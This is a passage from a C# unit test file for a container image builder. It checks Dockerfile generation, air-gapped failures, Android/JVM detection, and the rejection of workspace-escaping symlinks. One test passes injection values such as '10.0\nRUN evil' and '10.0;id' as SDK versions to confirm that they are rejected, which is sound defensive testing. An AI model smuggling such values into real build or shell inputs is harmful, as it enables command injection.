        Assert.Throws<ArgumentException>(() => CreateBuilder().ResolveStackImage(scope, LinuxAmd64));
    }

    [Theory]
    [InlineData("10.0\nRUN evil")]
    [InlineData("10.0;id")]
    public void GenerateDockerfile_MaliciousSdkVersion_ThrowsArgumentException(string sdkVersion)
    {
        var spec = new ContainerStackImageSpec(
            "ncf-stack-badver:v7",
            ["dotnet"],
            new Dictionary<string, string> { [CodeStack.DotNet] = sdkVersion },
            [],
            IncludePlaywrightDeps: false,
            IncludeAndroidSdk: false,
            Platform: null,
            TargetArchitecture: "amd64",
            CustomDockerfilePath: null,
            IsBaseImage: false,
            ExtraPathDirectories: [],
            StackEnvironmentVariables: new Dictionary<string, string>());

        Assert.Throws<ArgumentException>(() => CreateBuilder().GenerateDockerfile(spec));
    }

    [Fact]
    public async Task EnsureImageReadyAsync_AirGappedMode_FailsFastWhenBaseMissingOrOfflineDirEmpty()
    {
        var emptyOfflineDir = Path.Combine(_tempDir, "empty-nupkgs");
        Directory.CreateDirectory(emptyOfflineDir);

        var baseMissingRunner = new Mock<IProcessRunner>();
        baseMissingRunner.Setup(r => r.RunAsync(It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("inspect")), It.IsAny<CancellationToken>()))
            .ReturnsAsync(new ProcessExecutionResult(1, string.Empty, "No such image"));

        var builder = CreateBuilder(baseMissingRunner, new ExecutionEnvironmentProviderOptions
        {
            OfflineToolPackagesDirectory = emptyOfflineDir
        });

        var baseSpec = new ContainerStackImageSpec(
            ContainerStackImageBuilder.BaseImageTag, [], new Dictionary<string, string>(), [], false, false, null, "amd64", null, true, [], new Dictionary<string, string>());
        var baseEx = await Assert.ThrowsAsync<InvalidOperationException>(() =>
            builder.EnsureImageReadyAsync(baseSpec, false, null, "wsl.exe", "docker", airGappedMode: true));
        Assert.Contains("AirGappedMode", baseEx.Message);

        var freshCreated = DateTime.UtcNow.ToString("O");
        var stackMissingRunner = new Mock<IProcessRunner>();
        stackMissingRunner.Setup(r => r.RunAsync(It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("inspect") && s.ArgumentList!.Contains(ContainerStackImageBuilder.BaseImageTag)), It.IsAny<CancellationToken>()))
            .ReturnsAsync(new ProcessExecutionResult(0, $"{freshCreated},amd64,{{\"ncf.dockerfile.sha12\":\"{ContainerStackImageBuilder.ComputeBaseDockerfileHash()}\"}}\n", string.Empty));
        stackMissingRunner.Setup(r => r.RunAsync(It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("inspect") && s.ArgumentList!.Contains("ncf-agent-dotnet:v7")), It.IsAny<CancellationToken>()))
            .ReturnsAsync(new ProcessExecutionResult(1, string.Empty, "No such image"));

        var stackBuilder = CreateBuilder(stackMissingRunner, new ExecutionEnvironmentProviderOptions
        {
            OfflineToolPackagesDirectory = emptyOfflineDir
        });
        var dotnetSpec = new ContainerStackImageSpec(
            "ncf-agent-dotnet:v7", ["dotnet"], new Dictionary<string, string>(), [], false, false, null, "amd64", null, false, [], new Dictionary<string, string>());
        var stackEx = await Assert.ThrowsAsync<InvalidOperationException>(() =>
            stackBuilder.EnsureImageReadyAsync(dotnetSpec, false, null, "wsl.exe", "docker", airGappedMode: true));
        Assert.Contains(".nupkg", stackEx.Message);
    }

    [Fact]
    public void ResolveStackImage_PureJvmAndroidRepo_DoesNotAddDotnetSdkOrWorkload()
    {
        var wks = Path.Combine(_tempDir, "jvm-android");
        Directory.CreateDirectory(wks);
        File.WriteAllText(Path.Combine(wks, "build.gradle.kts"), "plugins { id(\"com.android.application\") }");
        File.WriteAllText(Path.Combine(wks, "AndroidManifest.xml"), "<manifest package=\"com.example.app\" />");

        var scope = SandboxScopeDescriptor.ForWorkspace(new Workspace { Id = 12, RepositoryPath = wks });
        var spec = CreateBuilder().ResolveStackImage(scope, LinuxAmd64);

        Assert.Contains(CodeStack.Jvm, spec.Stacks);
        Assert.DoesNotContain(CodeStack.DotNet, spec.Stacks);
        Assert.Empty(spec.DotnetWorkloads);
        Assert.True(spec.IncludeAndroidSdk);

        var dockerfile = CreateBuilder().GenerateDockerfile(spec);
        Assert.Contains("eclipse-temurin:21-jdk", dockerfile);
        Assert.Contains("ANDROID_HOME=/opt/android-sdk", dockerfile);
        Assert.DoesNotContain("ncf-dotnet-stage", dockerfile);
        Assert.DoesNotContain("dotnet workload install", dockerfile);
    }

    [Fact]
    public void ResolveStackImage_CustomDockerfileSymlinkEscapingWorkspace_ThrowsArgumentException()
    {
        var wks = Path.Combine(_tempDir, "symlink-wks");
        var outsideDir = Path.Combine(_tempDir, "outside");
        var cfgDir = Path.Combine(wks, ".nightcodeforge");
        Directory.CreateDirectory(cfgDir);
        Directory.CreateDirectory(outsideDir);
        var outsideDockerfile = Path.Combine(outsideDir, "Dockerfile");
        File.WriteAllText(outsideDockerfile, "FROM alpine:3.20\n");
        var linkPath = Path.Combine(cfgDir, "Dockerfile");

        try
        {
            File.CreateSymbolicLink(linkPath, outsideDockerfile);
        }
        catch (Exception ex) when (ex is UnauthorizedAccessException or IOException)
        {
            // Host OS policy disallows unprivileged symlink creation.
            return;
        }

        var scope = SandboxScopeDescriptor.ForWorkspace(new Workspace { Id = 13, RepositoryPath = wks });
        var exThrown = Assert.Throws<ArgumentException>(() => CreateBuilder().ResolveStackImage(scope, LinuxAmd64));
        Assert.Contains("symlink", exThrown.Message, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void ResolveStackImage_CustomDockerfileViaDirectorySymlinkEscapingWorkspace_ThrowsArgumentException()
    {
        var wks = Path.Combine(_tempDir, "dir-symlink-wks");
        var outsideDir = Path.Combine(_tempDir, "outside-dir");
        Directory.CreateDirectory(wks);
        Directory.CreateDirectory(outsideDir);
        File.WriteAllText(Path.Combine(outsideDir, "Dockerfile"), "FROM alpine:3.20\n");
        var cfgLink = Path.Combine(wks, ".nightcodeforge");

        try
        {
            Directory.CreateSymbolicLink(cfgLink, outsideDir);
        }
        catch (Exception ex) when (ex is UnauthorizedAccessException or IOException)
        {
            // Host OS policy disallows unprivileged symlink creation.
            return;
        }

        var scope = SandboxScopeDescriptor.ForWorkspace(new Workspace { Id = 14, RepositoryPath = wks });
        var exThrown = Assert.Throws<ArgumentException>(() => CreateBuilder().ResolveStackImage(scope, LinuxAmd64));
        Assert.Contains("symlink", exThrown.Message, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void ResolveStackImage_SymlinkedCsprojEscapingWorkspace_IsSkippedDuringMarkerDetection()
    {
        var wks = Path.Combine(_tempDir, "marker-symlink-wks");
        var outsideDir = Path.Combine(_tempDir, "marker-outside");
        Directory.CreateDirectory(wks);
        Directory.CreateDirectory(outsideDir);
        var outsideCsproj = Path.Combine(outsideDir, "Maui.csproj");
        File.WriteAllText(outsideCsproj, "<Project><PropertyGroup><UseMaui>true</UseMaui></PropertyGroup></Project>");
        var linkCsproj = Path.Combine(wks, "Maui.csproj");

        try
        {
            File.CreateSymbolicLink(linkCsproj, outsideCsproj);
        }
        catch (Exception ex) when (ex is UnauthorizedAccessException or IOException)
        {
            // Host OS policy disallows unprivileged symlink creation.
            return;
        }

        var scope = SandboxScopeDescriptor.ForWorkspace(new Workspace { Id = 15, RepositoryPath = wks });
        var spec = CreateBuilder().ResolveStackImage(scope, LinuxAmd64);

        Assert.False(spec.IncludeAndroidSdk);
        Assert.DoesNotContain("maui-android", spec.DotnetWorkloads);
    }
}
